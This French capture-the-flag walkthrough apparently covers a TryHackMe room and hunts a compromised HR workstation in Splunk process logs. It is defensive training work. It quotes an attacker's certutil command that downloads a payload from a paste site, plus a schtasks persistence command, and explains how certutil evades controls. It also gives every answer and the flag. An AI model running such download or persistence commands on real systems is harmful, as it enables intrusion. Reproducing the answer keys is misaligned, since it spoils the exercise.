# Benign — 1. Traquer un processus suspect dans Splunk

Une alerte IDS signale un **processus suspect** sur un poste du service **RH**. Les logs de **création de processus** (Event ID **4688**) des postes du réseau ont été ingérés dans **Splunk**, dans l'index **`win_eventlogs`**.

**Mission** : retrouver l'utilisateur compromis, le binaire utilisé pour télécharger le payload et l'origine du téléchargement.

| Élément | Détail |
|:--|:--|
| **Index** | `win_eventlogs` |
| **Période** | Mars 2022 (time picker : du 01/03/2022 au 31/03/2022) |
| **Type de log** | Event ID **4688** : création de processus |
| **Domaine** | `cybertees.local` |

| Service | Utilisateurs | Postes |
|:--|:--|:--|
| **IT** | James, Moin, Katrina | — |
| **RH** | Haroon, Chris, Diana | `HR_01`, `HR_02`… |
| **Marketing** | Bell, Amelia, Deepak | — |

> [!TIP]
> Méthode utilisée dans toute la room : **`rare`** pour faire ressortir ce qui n'apparaît qu'une fois. Voir la fiche [Splunk](../../02-Notes/10-Cheatsheet_Splunk.md).

---

## 1. Questions

### Question 1 — Combien de logs ont été ingérés pour le mois de mars 2022 ?

**Méthode** : régler le **time picker** sur mars 2022, puis lancer la recherche sur l'index.

```spl
index=win_eventlogs
```

![Nombre d'événements en mars 2022](00-Images/logs_mars.png)

**Réponse** : `13959`

### Question 2 — Un compte usurpateur apparaît dans les logs : quel est son nom ?

**Méthode** : lister les utilisateurs du moins fréquent au plus fréquent.

```spl
index=win_eventlogs | rare limit=20 UserName
```

![Utilisateurs les plus rares](00-Images/rare_username.png)

Le compte **`Amel1a`** n'apparaît **qu'une seule fois**, à côté du vrai compte `Amelia` (1 071 événements) : le `i` a été remplacé par un `1`. C'est du **typosquatting** de nom de compte, fait pour passer inaperçu à la lecture.

**Réponse** : `Amel1a`

### Question 3 — Quel utilisateur RH exécute des tâches planifiées ?

**Méthode** : rechercher `schtasks`, puis ouvrir le champ **CommandLine** dans la barre de gauche pour voir ses valeurs.

```spl
index=win_eventlogs schtasks
```

![Valeurs de CommandLine pour schtasks](00-Images/schtasks_commandline.png)

Parmi les commandes système habituelles (tâches Office et Windows), une seule **crée** une tâche :

```text
/create /tn OfficUpdater /tr "C:\Users\Chris.fort\AppData\Local\Temp\update.exe" /sc onstart
```

On ouvre l'événement correspondant :

```spl
index=win_eventlogs schtasks CommandLine="*OfficUpdater*"
```

![L'événement de création de la tâche](00-Images/schtasks_event.png)

| Champ | Valeur |
|:--|:--|
| UserName | **`Chris.fort`** |
| HostName | `HR_02` |
| EventTime | 2022-03-06 14:23:40 |
| ProcessName | `C:\Windows\System32\schtasks.exe` |

La tâche **`OfficUpdater`** (faute volontaire, pour imiter « Office Updater ») lance un `update.exe` depuis le dossier **`Temp`** de l'utilisateur **à chaque démarrage** (`/sc onstart`) : c'est un mécanisme de **persistance**.

> [!NOTE]
> Dans ma première version, j'avais recopié toute la ligne de commande dans le filtre, en échappant chaque `\` et chaque `"`. Un joker (`CommandLine="*OfficUpdater*"`) donne le même résultat, beaucoup plus simplement.

**Réponse** : `Chris.fort`

### Question 4 — Quel utilisateur RH a utilisé un binaire système (LOLBIN) pour télécharger un payload depuis un site de partage ?

**Méthode** : se limiter aux postes RH et chercher les lignes de commande rares.

```spl
index=win_eventlogs HostName=*HR* | rare limit=20 CommandLine UserName
```

![Lignes de commande rares sur les postes RH](00-Images/rare_commandline_hr.png)

Une ligne sort immédiatement :

```text
certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe
```

exécutée par **`haroon`**.

**Réponse** : `haroon`

### Question 5 — Quel processus système (LOLBIN) a servi à contourner les contrôles de sécurité ?

**Méthode** : rechercher le fichier téléchargé pour obtenir l'événement complet.

```spl
index=win_eventlogs benign.exe
```

![L'événement certutil](00-Images/certutil_event.png)

**`certutil.exe`** est un outil Windows **légitime et signé**, prévu pour gérer les certificats. L'option **`-urlcache -f`** le détourne pour **télécharger n'importe quel fichier** : le téléchargement passe pour une activité système et échappe aux contrôles qui bloquent les navigateurs ou PowerShell.

**Réponse** : `certutil.exe`

### Question 6 — À quelle date le binaire a-t-il été exécuté par le poste infecté ? (AAAA-MM-JJ)

Même événement, champ **EventTime** : `2022-03-04T10:38:28Z`, sur le poste **`HR_01`**.

**Réponse** : `2022-03-04`

### Question 7 — Quel site tiers a été utilisé pour télécharger le payload ?

Dans la ligne de commande : `https://controlc.com/e4d11035`. **ControlC** est un site de partage de texte, comme Pastebin.

**Réponse** : `controlc.com`

### Question 8 — Quel fichier a été enregistré sur le poste depuis le serveur C2 ?

Le dernier argument de `certutil` est le **nom du fichier de sortie**.

**Réponse** : `benign.exe`

### Question 9 — Le fichier contient un motif `THM{...}` : lequel ?

**Méthode** : ouvrir l'URL dans le navigateur (le contenu hébergé dans la room est inoffensif).

![Contenu hébergé sur controlc.com](00-Images/flag.png)

**Réponse** : `THM{KJ&*H^B0}`

### Question 10 — Quelle est l'URL contactée par le poste infecté ?

**Réponse** : `https://controlc.com/e4d11035`

---

> [!TIP]
> **À retenir**
> - **`rare`** fait ressortir en une requête le compte usurpateur (`Amel1a`) et la commande malveillante (`certutil`).
> - Cliquer sur un champ dans la barre de gauche (**CommandLine**) affiche ses valeurs sans écrire de requête.
> - **`certutil -urlcache -f <URL> <fichier>`** est un grand classique des **LOLBINs** : un binaire Windows légitime détourné pour télécharger.
